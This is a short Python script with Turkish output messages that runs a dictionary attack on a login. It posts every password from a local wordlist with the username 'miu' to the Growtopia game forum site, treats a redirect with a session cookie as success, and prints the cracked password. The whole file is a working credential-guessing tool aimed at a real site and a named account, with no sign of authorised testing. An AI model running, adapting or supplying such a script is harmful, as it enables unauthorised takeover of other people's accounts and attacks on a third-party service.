import requests

url = "https://growtopiagame.com/forums"
username = "miu"

session = requests.Session()
found = False

with open("passwords.txt", "r", encoding="utf-8", errors="ignore") as f:
    for line in f:
        pw = line.strip()
        if not pw:
            continue

        r = session.post(
            url,
            data={
                "username": username,
                "password": pw
            },
            allow_redirects=False
        )

        if r.status_code == 302 and "session" in session.cookies:
            print("\n[+] LOGIN GERÇEKTEN BAŞARILI")
            print("Username:", username)
            print("Password:", pw)
            found = True
            break
        else:
            print("[-] Failed:", pw)

# 🔚 Döngü bittikten sonra
if found:
    print("\n✔ Doğru şifre bulundu, işlem durduruldu.")
else:
    print("\n✖ Dosyadaki hiçbir şifre işe yaramadı.")

input("\nÇıkmak için Enter'a bas...")